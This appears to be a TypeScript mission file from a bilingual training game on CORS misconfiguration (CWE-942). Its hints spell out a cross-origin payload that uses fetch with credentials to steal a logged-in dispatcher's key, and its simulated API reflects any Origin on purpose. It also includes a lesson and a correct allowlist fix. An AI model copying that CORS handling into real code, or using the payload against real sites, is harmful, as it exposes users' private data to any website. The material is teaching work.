import { got, sent } from '../steps';
import { badJson, bearer, setPhase } from '../common';
import { cookies, html, json, notFound, readBody, text, type Req, type Res } from '../../net/http';
import { open } from '../../net/page';
import type { Mission } from '../types';

const SESSION = 'ps-90c4e2';
const KEY = 'steppe-6d13fa';

export const guest: Mission = {
  id: 'guest',
  title: { en: 'Any guest is welcome', ru: 'Гостям всегда рады' },
  weakness: { name: { en: 'CORS that trusts everybody', ru: 'CORS, который верит всем' }, cwe: 942 },
  brief: {
    en: 'The dispatcher works in a browser and is signed in all day. Their key lies in the API, and only their cookie opens it. Normally a browser does not let one site read what another one answers. But partners had complained that nothing worked, and somebody made the API friendlier.',
    ru: 'Диспетчер работает в браузере и целый день не выходит из аккаунта. Ключ лежит в API, и открывает его только cookie диспетчера. Обычно браузер не даёт одному сайту читать ответы другого. Но партнёры жаловались, что ничего не работает, и кто-то сделал API дружелюбнее.',
  },
  known: [
    { en: 'The API: {{curl -i http://api.polyn.test/me}}', ru: 'API: {{curl -i http://api.polyn.test/me}}' },
    { en: 'A page of your own: {{curl -d "name=hello&html=<b>Hi</b>" http://pages.test/new}}', ru: 'Своя страница: {{curl -d "name=hello&html=<b>Hi</b>" http://pages.test/new}}' },
    { en: 'The dispatcher opens links: {{curl -d "link=http://pages.test/hello" http://api.polyn.test/feedback}}', ru: 'Диспетчер открывает ссылки: {{curl -d "link=http://pages.test/hello" http://api.polyn.test/feedback}}' },
    { en: 'Whatever your page can read turns up here: {{http://catch.test/}}', ru: 'Всё, что смогла прочитать твоя страница, появится здесь: {{http://catch.test/}}' },
  ],
  hints: [
    {
      en: 'A browser writes in Origin which site a request comes from. Say you are a stranger and look at the headers of the answer: {{curl -i -H "Origin: http://pages.test" http://api.polyn.test/me}}',
      ru: 'В Origin браузер пишет, с какого сайта пришёл запрос. Назовись чужим и посмотри на заголовки ответа: {{curl -i -H "Origin: http://pages.test" http://api.polyn.test/me}}',
      done: got(/access-control-allow-origin: (?!null)\S/),
    },
    {
      en: 'The API repeats any name it hears and allows cookies as well. So a page on any site may ask it in the name of the one who has opened that page. {{fetch}} sends cookies only if it is told to: {{credentials:"include"}}',
      ru: 'API повторяет любое услышанное имя да ещё и разрешает cookie. Значит, страница с любого сайта может спросить его от имени того, кто её открыл. {{fetch}} отправляет cookie, только если попросить: {{credentials:"include"}}',
      done: sent(/fetch\(.*include/s),
    },
    {
      en: 'Make the page: {{curl -d \'name=trap&html=<script>fetch("http://api.polyn.test/me",{credentials:"include"})</script>\' http://pages.test/new}} Send it: {{curl -d "link=http://pages.test/trap" http://api.polyn.test/feedback}} And look: {{http://catch.test/}}',
      ru: 'Сделай страницу: {{curl -d \'name=trap&html=<script>fetch("http://api.polyn.test/me",{credentials:"include"})</script>\' http://pages.test/new}} Отправь её: {{curl -d "link=http://pages.test/trap" http://api.polyn.test/feedback}} И посмотри: {{http://catch.test/}}',
      done: got(new RegExp(KEY)),
    },
    {
      en: `{{curl -H "Authorization: Bearer ${KEY}" -d '{"phase":"EW"}' http://api.polyn.test/signals/M-25}}`,
      ru: `{{curl -H "Authorization: Bearer ${KEY}" -d '{"phase":"EW"}' http://api.polyn.test/signals/M-25}}`,
    },
  ],
  route: ['W4', 'M-25', 'M-26', 'M-27', 'M-21', 'M-15', 'M-16', 'M-17', 'M-11', 'M-05', 'N4'],
  from: { kind: 'hotel', name: { en: 'Caravanserai', ru: 'Караван-сарай' } },
  to: { kind: 'villa', name: { en: 'Tea house', ru: 'Чайхана' } },
  seed: 2,
  lesson: {
    en: 'The cookie was not stolen and the API was not broken into: the dispatcher\'s own browser asked politely and was allowed to pass the answer on. Send any API an Origin of your own. If it comes back in access-control-allow-origin next to allow-credentials: true, every site can read what the user can read.',
    ru: 'Cookie никто не украл, API никто не взламывал: браузер диспетчера сам вежливо спросил и получил разрешение передать ответ дальше. Отправь любому API свой Origin. Если он вернулся в access-control-allow-origin, а рядом стоит allow-credentials: true, любой сайт прочитает всё, что видит пользователь.',
  },
  fix: {
    ask: { en: 'How do you let partners in and nobody else?', ru: 'Как пустить партнёров и больше никого?' },
    options: [
      {
        code: `if (origin.includes('polyn.test')) allow(origin);`,
        why: {
          en: 'polyn.test.evil.test contains these letters too, and so does notpolyn.test.',
          ru: 'В polyn.test.evil.test эти буквы тоже есть, и в notpolyn.test тоже.',
        },
      },
      {
        code: `const PARTNERS = new Set(['http://map.polyn.test']);
if (PARTNERS.has(origin)) {
  res.set('Access-Control-Allow-Origin', origin);
  res.set('Access-Control-Allow-Credentials', 'true');
}
res.vary('Origin');`,
        ok: true,
        why: {
          en: 'A list of whole names, compared as a whole. Everybody else gets no header, and the browser keeps the answer to itself.',
          ru: 'Список полных имён, и сравниваются они целиком. Остальные не получают заголовка, и браузер никому не показывает ответ.',
        },
      },
      {
        code: `if (!req.headers.origin) return res.sendStatus(403);`,
        why: { en: 'The trap does send its Origin, as every browser does. It is the answer to it that matters.', ru: 'Ловушка-то свой Origin присылает, как любой браузер. Важно, что ей на это отвечают.' },
      },
    ],
  },
  create: () => {
    const pages = new Map<string, string>();
    let caught: string[] = [];
    const api = (req: Req): Res => {
      const origin = req.headers.origin;
      const cors = origin ? { 'access-control-allow-origin': origin, 'access-control-allow-credentials': 'true' } : {};
      if (cookies(req).desk !== SESSION) return json(401, { error: 'sign in first' }, cors);
      return json(200, { name: 'r.saran', role: 'dispatcher', key: KEY }, cors);
    };
    return {
      hosts: {
        'api.polyn.test': (req, ctx) => {
          if (req.path === '/') return text(200, 'Polyn API.\nGET  /me              who am I, and my key (cookie)\nPOST /signals/M-01    {"phase":"NS"} with a Bearer key\nPOST /feedback        link: the dispatcher will have a look');
          if (req.path === '/me') return api(req);
          if (req.path === '/feedback') {
            if (req.method !== 'POST') return json(405, { error: 'use POST' });
            const name = /^(?:http:\/\/)?pages\.test\/([\w-]+)$/.exec(String((readBody(req) ?? {}).link ?? ''))?.[1];
            const page = name && pages.get(name);
            if (!page) return text(400, 'The dispatcher could not open this link. Pages live at http://pages.test/NAME');
            const seen = open(page, { origin: 'http://pages.test', cookies: { 'api.polyn.test': `desk=${SESSION}` }, load: (r) => (r.host === 'api.polyn.test' && r.path === '/me' ? api(r) : r.host === 'api.polyn.test' ? notFound() : null) });
            caught = [...caught, ...seen.map((s) => `/${name} asked ${s.url}\n${s.read ?? s.why}`)].slice(-5);
            return text(200, 'Thank you! The dispatcher has looked at your page.');
          }
          const id = /^\/signals\/([\w-]+)$/.exec(req.path)?.[1];
          if (!id) return notFound();
          if (bearer(req.headers.authorization) !== KEY) return json(401, { error: 'no such key' });
          if (req.method !== 'POST') return json(405, { error: 'use POST' });
          const body = readBody(req);
          return body ? setPhase(ctx, id, body.phase) : badJson();
        },
        'pages.test': (req) => {
          if (req.path === '/') return text(200, `Free pages for everybody.\nPOST /new  name, html\nPages: ${[...pages.keys()].map((n) => `/${n}`).join(' ') || 'none yet'}`);
          if (req.path === '/new') {
            if (req.method !== 'POST') return json(405, { error: 'use POST' });
            const { name = '', html: body = '' } = (readBody(req) ?? {}) as Record<string, string>;
            if (!/^[\w-]{1,30}$/.test(String(name)) || name === 'new') return json(400, { error: 'name: letters, digits and dashes' });
            if (pages.size >= 50) pages.delete([...pages.keys()][0]);
            pages.set(String(name), String(body).slice(0, 3000));
            return text(200, `Your page: http://pages.test/${name}`);
          }
          const page = pages.get(req.path.slice(1));
          return page === undefined ? notFound() : html(200, page);
        },
        'catch.test': (req) => (req.path === '/' ? text(200, caught.join('\n\n') || 'Nothing yet.') : notFound()),
      },
    };
  },
};
